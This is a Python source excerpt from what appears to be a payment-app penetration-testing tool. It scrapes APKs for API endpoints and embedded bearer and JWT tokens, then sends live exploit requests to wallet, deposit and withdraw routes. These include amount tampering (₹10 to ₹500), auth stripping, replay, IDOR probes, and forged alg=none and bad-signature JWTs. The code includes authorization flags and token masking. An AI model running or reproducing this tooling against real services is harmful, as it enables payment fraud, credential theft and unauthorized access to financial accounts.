            "method": method,
            "url": target_url,
            "status": main_status,
            "body_preview": main_body,
            "error": main_error,
            "confirms_tampered_amount": confirms,
        },
        "before_read": before_result,
        "after_read": after_result,
        "final_read": final_result,
        "balance_attempts": before_attempts + after_attempts,
        "unauth_check": {
            "method": method,
            "url": target_url,
            "status": unauth_status,
            "accepted_without_auth": unauth_accepted,
            "body_preview": unauth_body,
        },
        "replay_check": {
            "status": replay_status,
            "accepted": replay_accepted,
            "guard_present": replay_guard_present,
            "credited_again": replay_credited,
            "balance_after_replay": replay_after,
            "skipped_due_to_credit": replay_skipped,
            "body_preview": replay_body,
        },
        "idor_check": {
            "applicable": idor_applicable,
            "status": idor_status,
            "accepted_dummy_user": idor_accepted,
            "body_preview": idor_body,
        },
        "findings": findings,
        "safety": {
            "authorized_test_account_required": True,
            "public_target_only": True,
            "raw_token_stored": False,
            "read_methods_for_balance": ["GET"],
            "mutation_methods_allowed": sorted(SAFE_METHODS),
            "note": "Client-approved test account only. No production user account is targeted.",
        },
    }


# ---------------------------------------------------------------------------
# v4.9.0 add-on - built-in APK surface extraction + token tamper proof
# ---------------------------------------------------------------------------
TEXT_MEMBER_EXTS = (
    ".dex",
    ".so",
    ".xml",
    ".json",
    ".txt",
    ".js",
    ".dart",
    ".properties",
    ".env",
    ".yaml",
    ".yml",
    ".kt",
    ".java",
    ".smali",
)
APK_URL_RE = re.compile(
    r"https?://[a-zA-Z0-9.-]+(?::\d{2,5})?(?:/[A-Za-z0-9._/?=&%{}-]*)?"
)
APK_ROUTE_RE = re.compile(
    r"(?<![\w.])/(?:api(?:/v\d+)?/)?(?:[A-Za-z0-9_-]+/)*"
    r"(?:wallet|withdraw|withdrawal|balance|deposit|claim|bonus|login|auth|otp|payment|"
    r"payout|order|game|result|profile|credit)(?:/[A-Za-z0-9_-]+)*",
    re.IGNORECASE,
)
JWT_RE = re.compile(r"eyJ[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{0,}")
BEARER_TOKEN_RE = re.compile(r"(?i)bearer\s+([A-Za-z0-9._~+/-]{16,}=*)")
TOKEN_ASSIGN_RE = re.compile(
    r"(?i)(?:api[_-]?key|access[_-]?token|auth[_-]?token|id[_-]?token|token|secret)"
    r"\s*[:=]\s*[\"']([A-Za-z0-9._~+/-]{16,200})[\"']"
)
TOKEN_PLACEHOLDER_HINTS = (
    "your_",
    "your-",
    "example",
    "placeholder",
    "sample",
    "dummy",
    "xxxx",
    "insert_",
    "changeme",
    "todo",
    "test_token",
    "secret_key",
    "flutter",
    "dart:",
    "package:",
    "androidx",
    "kotlin",
    "com.google",
    "firebase",
    "googleapis",
    "gstatic",
    "schema",
    "w3.org",
)
MUTATION_HINTS = (
    "withdraw",
    "withdrawal",
    "payout",
    "deposit",
    "credit",
    "claim",
    "bonus",
    "payment",
    "order",
    "wallet",
)
BALANCE_HINTS = ("balance", "wallet", "profile")
KNOWN_TLDS = {
    "com", "net", "org", "io", "app", "dev", "in", "co", "ai", "xyz", "pro", "shop",
    "online", "site", "tech", "cloud", "me", "us", "uk", "de", "info", "biz", "tv",
    "live", "fun", "games", "bet", "win", "vip", "club", "store", "link", "one", "run",
    "money", "pay", "finance", "bank", "exchange", "capital", "credit", "loan",
    "insurance", "legal", "consulting", "security", "email", "chat", "social",
    "download", "stream", "video", "music", "art", "design", "studio", "travel",
    "health", "care", "education", "jobs", "team", "group", "global", "company",
    "business", "market", "trade", "invest", "fund", "wealth", "asset", "property",
    "rent", "energy", "city", "community", "foundation", "church", "love", "date",
    "family", "pet", "dog", "game", "gaming", "sport", "fitness", "coach", "wiki",
    "blog", "forum", "support", "help", "guide", "review", "deal", "sale", "gift",
    "toy", "fashion", "beauty", "jewelry", "watch", "shoes", "delivery", "express",
    "taxi", "car", "bike", "tours", "flights", "tickets", "events", "party", "film",
    "movie", "cinema", "show", "radio", "podcast", "magazine", "daily", "times",
    "today", "now", "fast", "quick", "smart", "best", "plus", "extra", "ultra",
    "mega", "super", "meta", "neo", "new", "go", "get", "buy", "sell", "send",
    "give", "make", "build", "create", "open", "free", "easy", "simple", "clean",
    "safe", "secure", "trust", "verified", "official", "real", "true", "genuine",
    "quality", "premium", "luxury", "elite", "prime", "top",
}
PLACEHOLDER_HOST_HINTS = (
    "client-site", "target-webapp", "yourdomain", "your-domain", "example",
    "localhost", "acme", "company.com", "site.com", "website.com",
)


def _plausible_host(host: str) -> bool:
    h = (host or "").lower().rstrip(".")
    if not h or "." not in h:
        return False
    if h.rsplit(".", 1)[-1] not in KNOWN_TLDS:
        return False
    return True


def _host_placeholder_penalty(host: str) -> int:
    h = (host or "").lower()
    if any(hint in h for hint in PLACEHOLDER_HOST_HINTS):
        return 10
    labels = h.split(".")
    if any(label in ("client", "target", "example", "test", "sample", "dummy", "yourdomain") for label in labels):
        return 5
    return 0


def _shannon_entropy(value: str) -> float:
    if not value:
        return 0.0
    freq: dict[str, int] = {}
    for ch in value:
        freq[ch] = freq.get(ch, 0) + 1
    total = len(value)
    return -sum((c / total) * __import__("math").log2(c / total) for c in freq.values())


def _apk_strings(apk_bytes: bytes, max_total: int = 12_000_000) -> str:
    """Extract printable strings from DEX/.so and text members of an APK."""
    chunks: list[str] = []
    total = 0
    try:
        zf = zipfile.ZipFile(io.BytesIO(apk_bytes))
    except Exception:
        return ""
    with zf:
        for info in zf.infolist():
            if info.file_size <= 0 or info.file_size > 8_000_000:
                continue
            name = info.filename.lower()
            if not name.endswith(TEXT_MEMBER_EXTS):
                continue
            try:
                data = zf.read(info)[:4_000_000]
            except Exception:
                continue
            if name.endswith((".dex", ".so")):
                runs = re.findall(rb"[ -~]{6,300}", data)
                text = "\n".join(r.decode("ascii", errors="ignore") for r in runs)
            else:
                text = data.decode("utf-8", errors="ignore")
            chunks.append(text)
            total += len(text)
            if total >= max_total:
                break
    return "\n".join(chunks)[:max_total]


def _jwt_shape(token: str) -> bool:
    parts = (token or "").split(".")
    if len(parts) != 3:
        return False
    header = _decode_jwt_part(parts[0])
    payload = _decode_jwt_part(parts[1])
    return bool(header and payload and header.get("alg") is not None)


def _decode_jwt_part(part: str) -> dict:
    try:
        pad = "=" * (-len(part) % 4)
        raw = base64.urlsafe_b64decode(part + pad)
        obj = json.loads(raw.decode("utf-8", errors="ignore"))
        return obj if isinstance(obj, dict) else {}
    except Exception:
        return {}


def _plausible_token(raw: str) -> bool:
    token = (raw or "").strip().strip("\"'")
    if not (14 <= len(token) <= 400):
        return False
    low = token.lower()
    if any(hint in low for hint in TOKEN_PLACEHOLDER_HINTS):
        return False
    if low.startswith(("http://", "https://", "bearer ")):
        return False
    if re.fullmatch(r"[\d.]+", token):
        return False
    if low.startswith(("rzp_live_", "rzp_test_", "sk_live_")):
        if not re.search(r"\d", token.split("_", 2)[-1]):
            return False
    if _jwt_shape(token):
        return True
    has_digit = bool(re.search(r"\d", token))
    if not has_digit:
        # Non-JWT identifiers without a digit are almost always SDK symbols.
        return False
    return _shannon_entropy(token) >= 3.0


def _clean_route(route: str) -> str:
    text = (route or "").strip().strip("\"'")
    text = re.split(r"[\s\"'<>\\]", text)[0]
    text = text.rstrip(".,;:)")
    if not text or len(text) > 140:
        return ""
    low = text.lower()
    if low.startswith(("/data/", "/system/", "/proc/", "/sdcard/", "/storage/", "/vendor/", "/mnt/")):
        return ""
    if any(ch in text for ch in ("{", "}", "%", "$")):
        return ""
    return text


def _rank_endpoint(url: str) -> int:
    low = (url or "").lower()
    if any(seg in low for seg in ("withdraw", "payout", "deposit", "credit", "claim", "bonus")):
        return 0
    if any(seg in low for seg in ("wallet", "balance")):
        return 1
    if any(seg in low for seg in ("login", "auth", "otp")):
        return 2
    return 3


def _extract_apk_surface_raw(apk_bytes: bytes, filename: str = "") -> dict:
    """Best-effort API surface + embedded token extraction. Raw tokens stay internal."""
    text = _apk_strings(apk_bytes)
    urls: list[str] = []
    for match in APK_URL_RE.findall(text):
        clean = match.rstrip(".,;:)")
        if clean and clean not in urls:
            urls.append(clean)
        if len(urls) >= 300:
            break

    routes: list[str] = []
    for match in APK_ROUTE_RE.findall(text):
        clean = _clean_route(match)
        if clean and clean not in routes:
            routes.append(clean)
        if len(routes) >= 60:
            break

    origin_entries = extract_backend_origins(urls, limit=3)
    origins = [
        entry["origin"]
        for entry in origin_entries
        if _plausible_host(urlparse(entry["origin"]).hostname or "")
    ]

    def _url_allowed(url: str) -> bool:
        host = (urlparse(url).hostname or "").lower().rstrip(".")
        if not _plausible_host(host):
            return False
        return not any(
            host == suffix or host.endswith("." + suffix)
            for suffix in AUTO_EXTRACT_IGNORE_SUFFIXES
        )

    endpoints: list[str] = []
    for origin in origins:
        for route in routes:
            candidate = origin + route
            if candidate not in endpoints:
                endpoints.append(candidate)
    for url in urls:
        low = url.lower()
        if not _url_allowed(url):
            continue
        if any(seg in low for seg in ("wallet", "withdraw", "balance", "deposit", "claim", "bonus", "login", "auth")):
            if url not in endpoints:
                endpoints.append(url)
    endpoints.sort(
        key=lambda u: (
            1 if _host_placeholder_penalty(urlparse(u).hostname or "") else 0,
            _rank_endpoint(u),
            _host_placeholder_penalty(urlparse(u).hostname or ""),
            len(u),
        )
    )
    endpoints = endpoints[:25]

    raw_tokens: list[str] = []
    for match in JWT_RE.findall(text):
        if _plausible_token(match) and match not in raw_tokens:
            raw_tokens.append(match)
    for match in BEARER_TOKEN_RE.findall(text):
        if _plausible_token(match) and match not in raw_tokens:
            raw_tokens.append(match)
    for match in TOKEN_ASSIGN_RE.findall(text):
        if _plausible_token(match) and match not in raw_tokens:
            raw_tokens.append(match)
        if len(raw_tokens) >= 5:
            break

    return {
        "filename": filename or "uploaded_target.apk",
        "sha256": hashlib.sha256(apk_bytes).hexdigest(),
        "size_mb": round(len(apk_bytes) / (1024 * 1024), 2),
        "origins": origins[:3],
        "routes": routes[:30],
        "endpoints": endpoints,
        "raw_tokens": raw_tokens[:5],
    }


def extract_apk_api_surface(apk_bytes: bytes, filename: str = "") -> dict:
    """Client-safe APK surface preview - raw token material is never returned."""
    raw = _extract_apk_surface_raw(apk_bytes, filename)
    tokens = raw.pop("raw_tokens", [])
    raw["tokens_masked"] = [mask_token(t) for t in tokens]
    raw["auto_token_available"] = bool(tokens)
    raw["next_step"] = (
        "Token APK se auto-detect hui hai; tamper run me token field blank chhodo to server use khud use karega."
        if tokens
        else "APK me token nahi mila; test ID ka bearer token manually paste karo."
    )
    return raw


def _b64url_encode(raw: bytes) -> str:
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode("ascii")


def _craft_alg_none(token: str) -> str | None:
    parts = (token or "").split(".")
    if len(parts) != 3:
        return None
    header = _b64url_encode(json.dumps({"alg": "none", "typ": "JWT"}, separators=(",", ":")).encode())
    return f"{header}.{parts[1]}."


def _craft_bad_signature(token: str) -> str | None:
    parts = (token or "").split(".")
    if len(parts) != 3:
        return None
    sig = parts[2] or "A"
    flipped = "A" if sig[-1] != "A" else "B"
    return f"{parts[0]}.{parts[1]}.{sig[:-1]}{flipped}"


async def _token_probe(
    client: httpx.AsyncClient,
    method: str,
    url: str,
    token: str,
    payload: dict,
    label: str,
) -> dict:
    try:
        resp = await client.request(
            method,
            url,
            headers=_headers(token, authorized=True),
            json=payload,
        )
        return {
            "label": label,
            "status": resp.status_code,
            "accepted": 200 <= resp.status_code < 300,
            "body_preview": _redact_text(resp.text, 200),
        }
    except Exception as exc:
        return {
            "label": label,
            "status": 0,
            "accepted": False,
            "error": type(exc).__name__,
        }


def _fallback_all_in_one_proof(amount_result: dict, token_check: dict) -> dict:
    base = _fallback_proof(
        amount_result.get("verdict") or "PROTECTED_REJECTED",
        amount_result.get("before_balance"),
        amount_result.get("after_balance"),
        float(amount_result.get("original_amount") or 10),
        float(amount_result.get("tampered_amount") or 500),
        int((amount_result.get("tampered_request") or {}).get("status") or 0),
    )
    alg = token_check.get("alg_none") or {}
    bad = token_check.get("tampered_signature") or {}
    stripped = token_check.get("stripped_auth") or {}
    token_hi = (
        f"Token tamper: bina auth -> HTTP {stripped.get('status')}, "
        f"alg=none -> {('HTTP ' + str(alg.get('status'))) if not alg.get('skipped') else 'skipped (extra credit avoided)'}, "
        f"signature tamper -> {('HTTP ' + str(bad.get('status'))) if not bad.get('skipped') else 'skipped'}."
    )
    token_en = (
        f"Token tamper: stripped auth -> HTTP {stripped.get('status')}, "
        f"alg=none -> {('HTTP ' + str(alg.get('status'))) if not alg.get('skipped') else 'skipped (extra credit avoided)'}, "
        f"signature tamper -> {('HTTP ' + str(bad.get('status'))) if not bad.get('skipped') else 'skipped'}."
    )
    out = dict(base)
    out["proof_summary_hi"] = (base["proof_summary_hi"] + " " + token_hi)[:1200]
    out["proof_summary_en"] = (base["proof_summary_en"] + " " + token_en)[:1200]
    if token_check.get("jwt_present"):
        out["headline_hi"] = "Token tampering + ₹10 → ₹500 amount tampering proof complete."
        out["headline_en"] = "Token tampering + ₹10 → ₹500 amount tampering proof complete."
    return out


async def run_all_in_one_tamper_poc(
    apk_bytes: bytes | None = None,
    target_url: str = "",
    balance_check_url: str = "",
    auth_token: str = "",
    original_amount: float = 10,
    tampered_amount: float = 500,
    sample_payload: dict | None = None,
    authorized_test_account: bool = False,
    api_keys: list[str] | None = None,
    model: str = "",
    method: str = "POST",
    filename: str = "",
) -> dict:
    """APK extraction + token tampering + amount tampering + replay + IDOR proof.

    Requires explicit `authorized_test_account=True`. Only one amount request
    (plus guarded control probes) is sent, and every token stays masked in the
    returned proof.
    """
    if authorized_test_account is not True:
        raise ValueError("Explicit authorized_test_account=True confirmation is required")

    target_url = _flexible_url(target_url)
    balance_check_url = _flexible_url(balance_check_url) if balance_check_url else ""

    apk_surface: dict = {}
    raw_tokens: list[str] = []
    if apk_bytes:
        raw_surface = _extract_apk_surface_raw(apk_bytes, filename)
        raw_tokens = raw_surface.pop("raw_tokens", [])
        apk_surface = raw_surface
        apk_surface["tokens_masked"] = [mask_token(t) for t in raw_tokens]
        apk_surface["auto_token_available"] = bool(raw_tokens)
        if not target_url and raw_surface.get("endpoints"):
            target_url = raw_surface["endpoints"][0]
        if not target_url and raw_surface.get("origins"):
            target_url = raw_surface["origins"][0]
        if not balance_check_url:
            target_host = (urlparse(target_url).hostname or "").lower()
            for endpoint in raw_surface.get("endpoints") or []:
                if not any(hint in endpoint.lower() for hint in BALANCE_HINTS):
                    continue
                host = (urlparse(endpoint).hostname or "").lower()
                if target_host and host != target_host:
                    continue
                if _host_placeholder_penalty(host):
                    continue
                balance_check_url = endpoint
                break

    token_source = "user"
    if not auth_token and raw_tokens:
        auth_token = raw_tokens[0]
        token_source = "apk_extracted"
    if not target_url:
        raise ValueError("target_url is required (no backend endpoint could be extracted from the APK)")

    amount_result = await run_authorized_amount_tamper_poc(
        target_url=target_url,
        balance_check_url=balance_check_url,
        method=method,
        auth_token=auth_token,
        original_amount=original_amount,
        tampered_amount=tampered_amount,
        sample_payload=sample_payload,
        authorized_test_account=True,
        api_keys=api_keys,
        model=model,
    )

    payload = copy.deepcopy(sample_payload) if isinstance(sample_payload, dict) and sample_payload else {}
    if not payload:
        payload = {"amount": original_amount}
    if _replace_money_fields(payload, float(original_amount), float(tampered_amount)) == 0:
        payload["amount"] = tampered_amount

    token_check: dict = {
        "jwt_present": _jwt_shape(auth_token),
        "token_source": token_source if auth_token else "none",
        "token_masked": mask_token(auth_token),
        "stripped_auth": {
            "status": (amount_result.get("unauth_check") or {}).get("status"),
            "accepted": bool((amount_result.get("unauth_check") or {}).get("accepted_without_auth")),
        },
        "session_replay": amount_result.get("replay_check"),
    }
    guard = amount_result.get("verdict") != "VULNERABLE_AMOUNT_CREDITED"
    skip_reason = "amount already credited; extra credit avoided"
    if auth_token:
        timeout = httpx.Timeout(20.0, connect=8.0)
        async with httpx.AsyncClient(timeout=timeout, follow_redirects=False) as client:
            if token_check["jwt_present"]:
                if guard:
                    token_check["alg_none"] = await _token_probe(
                        client, method, target_url, _craft_alg_none(auth_token) or auth_token,
                        payload, "alg_none",
                    )
                    token_check["tampered_signature"] = await _token_probe(
                        client, method, target_url, _craft_bad_signature(auth_token) or auth_token,
                        payload, "tampered_signature",
                    )
                else:
                    token_check["alg_none"] = {
                        "label": "alg_none", "status": -1, "accepted": False,
                        "skipped": True, "reason": skip_reason,
                    }
                    token_check["tampered_signature"] = {
                        "label": "tampered_signature", "status": -1, "accepted": False,
                        "skipped": True, "reason": skip_reason,
                    }
            else:
                token_check["alg_none"] = {
                    "label": "alg_none", "status": -1, "accepted": False,
                    "skipped": True, "reason": "token is not a JWT",
                }
                token_check["tampered_signature"] = {
                    "label": "tampered_signature", "status": -1, "accepted": False,
                    "skipped": True, "reason": "token is not a JWT",
                }
    else:
        token_check["alg_none"] = {
            "label": "alg_none", "status": -1, "accepted": False,
            "skipped": True, "reason": "no token provided or extracted",
        }
        token_check["tampered_signature"] = {
            "label": "tampered_signature", "status": -1, "accepted": False,
            "skipped": True, "reason": "no token provided or extracted",
        }

    token_vulnerable = bool(
        token_check["stripped_auth"].get("accepted")
        or (token_check.get("alg_none") or {}).get("accepted")
        or (token_check.get("tampered_signature") or {}).get("accepted")
    )
    if token_vulnerable:
        token_verdict = "TOKEN_VULNERABLE"
    elif not auth_token:
        token_verdict = "TOKEN_NOT_TESTED"
    elif token_check["jwt_present"] and guard:
        token_verdict = "TOKEN_PROTECTED"
    elif token_check["jwt_present"] and not guard:
        token_verdict = "TOKEN_PARTIAL"
    else:
        token_verdict = "TOKEN_OPAQUE"

    findings = list(amount_result.get("findings") or [])
    if (token_check.get("alg_none") or {}).get("accepted"):
        findings.append(
            _finding(
                "CRITICAL: JWT alg=none Token Accepted",
                "CRITICAL: JWT alg=none token accept ho gaya",
                "Critical",
                target_url,
                f"Unsigned alg=none token -> HTTP {(token_check.get('alg_none') or {}).get('status')}",
                "The server accepted an unsigned JWT, so an attacker can forge any identity or amount claim.",
                "Server ne unsigned JWT accept kar liya, jisse attacker koi bhi identity ya amount claim forge kar sakta hai.",
                "Reject alg=none, pin RS256/ES256 and verify the signature before reading any claim.",
                category="Auth, Session & Token Security",
            )
        )
    if (token_check.get("tampered_signature") or {}).get("accepted"):
        findings.append(
            _finding(
                "CRITICAL: JWT Signature Not Verified (Tampered Token Accepted)",
                "CRITICAL: JWT signature verify nahi hua (tampered token accept)",
                "Critical",
                target_url,
                f"Modified signature token -> HTTP {(token_check.get('tampered_signature') or {}).get('status')}",
                "A token with a modified signature was accepted, so claims are not cryptographically verified.",
                "Modified signature wala token accept hua, matlab claims cryptographically verify nahi ho rahe.",
                "Verify JWT signatures with a pinned key/algorithm and reject any decode-without-verify path.",
                category="Auth, Session & Token Security",
            )
        )
    if token_verdict == "TOKEN_PROTECTED":
        findings.append(
            _finding(
                "Token Tamper Probes Rejected (Stripped / alg=none / Bad Signature)",
                "Token tamper probes reject hue (stripped / alg=none / bad signature)",
                "Info",
                target_url,
                "All token tamper probes were rejected by the server.",
                "The server rejected stripped, unsigned and signature-tampered tokens.",
                "Server ne stripped, unsigned aur signature-tampered tokens reject kiye.",
                "Keep JWT verification and auth-gate regression tests in CI.",
                confidence="VERIFIED PROTECTED (100%)",
                category="Auth, Session & Token Security",
            )
        )

    fallback = _fallback_all_in_one_proof(amount_result, token_check)
    ai = await ai_tamper_proof(
        amount_result.get("verdict") or "PROTECTED_REJECTED",
        amount_result.get("before_balance"),
        amount_result.get("after_balance"),
        amount_result.get("diff_balance"),
        float(amount_result.get("original_amount") or original_amount),
        float(amount_result.get("tampered_amount") or tampered_amount),
        int((amount_result.get("tampered_request") or {}).get("status") or 0),
        amount_result.get("unauth_check") or {},
        amount_result.get("replay_check") or {},
        amount_result.get("idor_check") or {},
        api_keys=api_keys,
        model=model,
        extra_context=(
            "TOKEN_TAMPER_CHECK: "
            + json.dumps(
                {
                    "token_verdict": token_verdict,
                    "jwt_present": token_check.get("jwt_present"),
                    "stripped_auth": token_check.get("stripped_auth"),
                    "alg_none": {
                        k: (token_check.get("alg_none") or {}).get(k)
                        for k in ("status", "accepted", "skipped")
                    },
                    "tampered_signature": {
                        k: (token_check.get("tampered_signature") or {}).get(k)
                        for k in ("status", "accepted", "skipped")
                    },
                    "duplicate_replay": {
                        k: (amount_result.get("replay_check") or {}).get(k)
                        for k in ("status", "accepted", "guard_present", "credited_again", "skipped_due_to_credit")
                    },
                },
                ensure_ascii=False,
            )[:1200]
        ),
        fallback_override=fallback,
    )

    out = dict(amount_result)
    out.update(
        {
            "all_in_one": True,
            "apk_extraction": apk_surface,
            "token_tamper_check": token_check,
            "token_verdict": token_verdict,
            "duplicate_claim_check": amount_result.get("replay_check") or {},
            "headline_hi": ai.get("headline_hi"),
            "headline_en": ai.get("headline_en"),
            "proof_summary_hi": ai.get("proof_summary_hi"),
            "proof_summary_en": ai.get("proof_summary_en"),
            "engine": ai.get("engine"),
            "next_actions": ai.get("next_actions") or amount_result.get("next_actions"),
            "findings": findings,
        }
    )
    return out


# ---------------------------------------------------------------------------
# v4.9.1 - smart SDK filter, auto-fill tamper config and safe pre-probe
# ---------------------------------------------------------------------------
AUTO_AMOUNT_KEYS = (
    "rechargeAmount",
    "orderAmount",
    "depositAmount",
    "bonus_amount",
    "win_amount",
    "amount",
    "money",
    "coins",
    "gold",
    "price",
    "credit",
    "value",
)
TRANSACTION_HINTS = (
    "recharge",
    "deposit",
    "createorder",
    "create-order",
    "order",
    "claim",
    "bonus",
    "withdraw",
    "payout",
    "bet",
    "spin",
    "credit",
    "pay",
    "wallet",
)
BALANCE_ROUTE_HINTS = ("balance", "userinfo", "user-info", "profile", "wallet")


def _is_noise_host(host: str) -> bool:
    h = (host or "").lower().rstrip(".")
    return any(h == suffix or h.endswith("." + suffix) for suffix in AUTO_EXTRACT_IGNORE_SUFFIXES)


def _surface_url_allowed(url: str) -> bool:
    host = (urlparse(url).hostname or "").lower().rstrip(".")
    return bool(host) and _plausible_host(host) and not _is_noise_host(host)


def _money_marker(text: str) -> bool:
    low = (text or "").lower()
    return any(
        key in low
        for key in (
            '"amount"', '"balance"', '"wallet"', '"coins"', '"credit"',
            '"money"', '"gold"', '"bonus"', '"deposit"',
        )
    )


def _detect_amount_key(text: str) -> str:
    hay = (text or "")[:200_000]
    for key in AUTO_AMOUNT_KEYS:
        if re.search(rf"(?i)[\"']?{re.escape(key)}[\"']?\s*[:=]", hay):
            return key
    return ""


def _pick_endpoint(endpoints: list[str], hints: tuple[str, ...]) -> str:
    for hint in hints:
        for endpoint in endpoints:
            if hint in endpoint.lower():
                return endpoint
    return ""


async def safe_tamper_precheck(
    transaction_url: str,
    balance_url: str = "",
    token: str = "",
) -> dict:
    """Non-destructive OPTIONS/GET pre-check. Never sends a mutating request."""
    out: dict = {"checked": False, "risk_detected": False, "reasons": [], "probes": []}
    candidates = [u for u in (transaction_url, balance_url) if u]
    if not candidates:
        return out
    for candidate in candidates:
        allowed, _resolved, reason = is_public_target(_flexible_url(candidate))
        if not allowed:
            out["probes"].append({"url": candidate, "skipped": reason})
            return out

    out["checked"] = True
    timeout = httpx.Timeout(4.0, connect=3.0)
    async with httpx.AsyncClient(
        timeout=timeout,
        follow_redirects=False,
        headers=_headers("", authorized=False),
    ) as client:
        if transaction_url:
            for method in ("OPTIONS", "GET"):
                try:
                    resp = await client.request(method, _flexible_url(transaction_url))
                except Exception as exc:
                    out["probes"].append({"label": "transaction", "method": method, "error": type(exc).__name__})
                    continue
                acao = str(resp.headers.get("access-control-allow-origin") or "")
                out["probes"].append(
                    {
                        "label": "transaction",
                        "method": method,
                        "status": resp.status_code,
                        "cors_wildcard": acao.strip() == "*",
                        "auth_gate": resp.status_code in (401, 403),
                    }
                )
                if method == "OPTIONS" and acao.strip() == "*":
                    out["reasons"].append("cors_wildcard_on_payment_route")
                if method == "GET" and 200 <= resp.status_code < 300 and _money_marker(resp.text[:8000]):
                    out["reasons"].append("unauthenticated_payment_route_2xx")
        if balance_url:
            try:
                resp = await client.get(_flexible_url(balance_url))
                body = resp.text[:8000]
                balance = None
                try:
                    balance = _extract_balance(resp.json())
                except Exception:
                    balance = _regex_balance(body)
                out["probes"].append(
                    {
                        "label": "balance",
                        "method": "GET",
                        "status": resp.status_code,
                        "balance_found": balance is not None,
                        "auth_gate": resp.status_code in (401, 403),
                    }
                )
                if 200 <= resp.status_code < 300 and balance is not None:
                    out["reasons"].append("unauthenticated_balance_read")
            except Exception as exc:
                out["probes"].append({"label": "balance", "method": "GET", "error": type(exc).__name__})

    out["reasons"] = sorted(set(out["reasons"]))
    out["risk_detected"] = bool(out["reasons"])
    return out


async def build_auto_fill_tamper_config(
    urls: list[str] | None = None,
    text: str = "",
    endpoints: list[str] | None = None,
    origins: list[str] | None = None,
    run_precheck: bool = True,
    token: str = "",
) -> dict:
    """Return a ready-to-use tamper config for any website/APK scan response."""
    raw_urls = [str(u).strip() for u in (urls or []) if str(u).strip()]
    raw_urls = [u for u in raw_urls if len(u) <= 2000]

    origin_list: list[str] = []
    for raw in (origins or []):
        candidate = _flexible_url(str(raw))
        host = (urlparse(candidate).hostname or "").lower()
        if candidate and _plausible_host(host):
            origin_list.append(candidate.rstrip("/"))
    if not origin_list:
        for entry in extract_backend_origins(raw_urls, limit=3):
            origin = entry["origin"]
            if _surface_url_allowed(origin):
                origin_list.append(origin)
    origin_list = list(dict.fromkeys(origin_list))
    origin_list.sort(key=lambda o: _host_placeholder_penalty(urlparse(o).hostname or ""))

    endpoint_list: list[str] = []
    for raw in (endpoints or []):
        candidate = _flexible_url(str(raw))
        host = (urlparse(candidate).hostname or "").lower()
        if candidate and _plausible_host(host):
            endpoint_list.append(candidate)
    for url in raw_urls:
        low = url.lower()
        if not any(hint in low for hint in TRANSACTION_HINTS + BALANCE_ROUTE_HINTS):
            continue
        if _surface_url_allowed(url):
            endpoint_list.append(url)
    endpoint_list = list(dict.fromkeys(endpoint_list))
    endpoint_list.sort(
        key=lambda u: (
            1 if _host_placeholder_penalty(urlparse(u).hostname or "") else 0,
            _rank_endpoint(u),
            len(u),
        )
    )

    primary_origin = origin_list[0] if origin_list else (
        f"{urlparse(endpoint_list[0]).scheme}://{urlparse(endpoint_list[0]).netloc}"
        if endpoint_list
        else ""
    )

    def _pick_on_primary(hints: tuple[str, ...]) -> str:
        if not primary_origin:
            return ""
        primary_host = (urlparse(primary_origin).hostname or "").lower()
        same_origin = [
            e for e in endpoint_list if (urlparse(e).hostname or "").lower() == primary_host
        ]
        return _pick_endpoint(same_origin, hints)

    suggested_transaction = (
        _pick_on_primary(TRANSACTION_HINTS)
        or primary_origin
        or _pick_endpoint(endpoint_list, TRANSACTION_HINTS)
    )
    suggested_balance = _pick_on_primary(BALANCE_ROUTE_HINTS)

    detected_amount_key = _detect_amount_key(text) or "amount"
    precheck = (
        await safe_tamper_precheck(suggested_transaction, suggested_balance, token)
        if run_precheck and suggested_transaction
        else {"checked": False, "risk_detected": False, "reasons": [], "probes": []}
    )

    noise_hosts = sorted(
        {
            (urlparse(u).hostname or "").lower()
            for u in raw_urls
            if (urlparse(u).hostname or "") and _is_noise_host(urlparse(u).hostname or "")
        }
    )

    return {
        "primary_origin": primary_origin,
        "suggested_transaction_url": suggested_transaction,
        "suggested_balance_url": suggested_balance or "",
        "suggested_method": "POST",
        "suggested_payload": {detected_amount_key: 10},
        "detected_amount_key": detected_amount_key,
        "auto_filled_tamper_ready": bool(suggested_transaction),
        "precheck_risk_detected": bool(precheck.get("risk_detected")),
        "precheck": precheck,
        "sdk_noise_hosts_filtered": noise_hosts[:12],
        "badge": (
            "⚡ Auto-Filled Tamper Ready"
            if precheck.get("risk_detected")
            else ("⚡ Auto-Fill Ready" if suggested_transaction else "No tamper target found")
        ),
    }
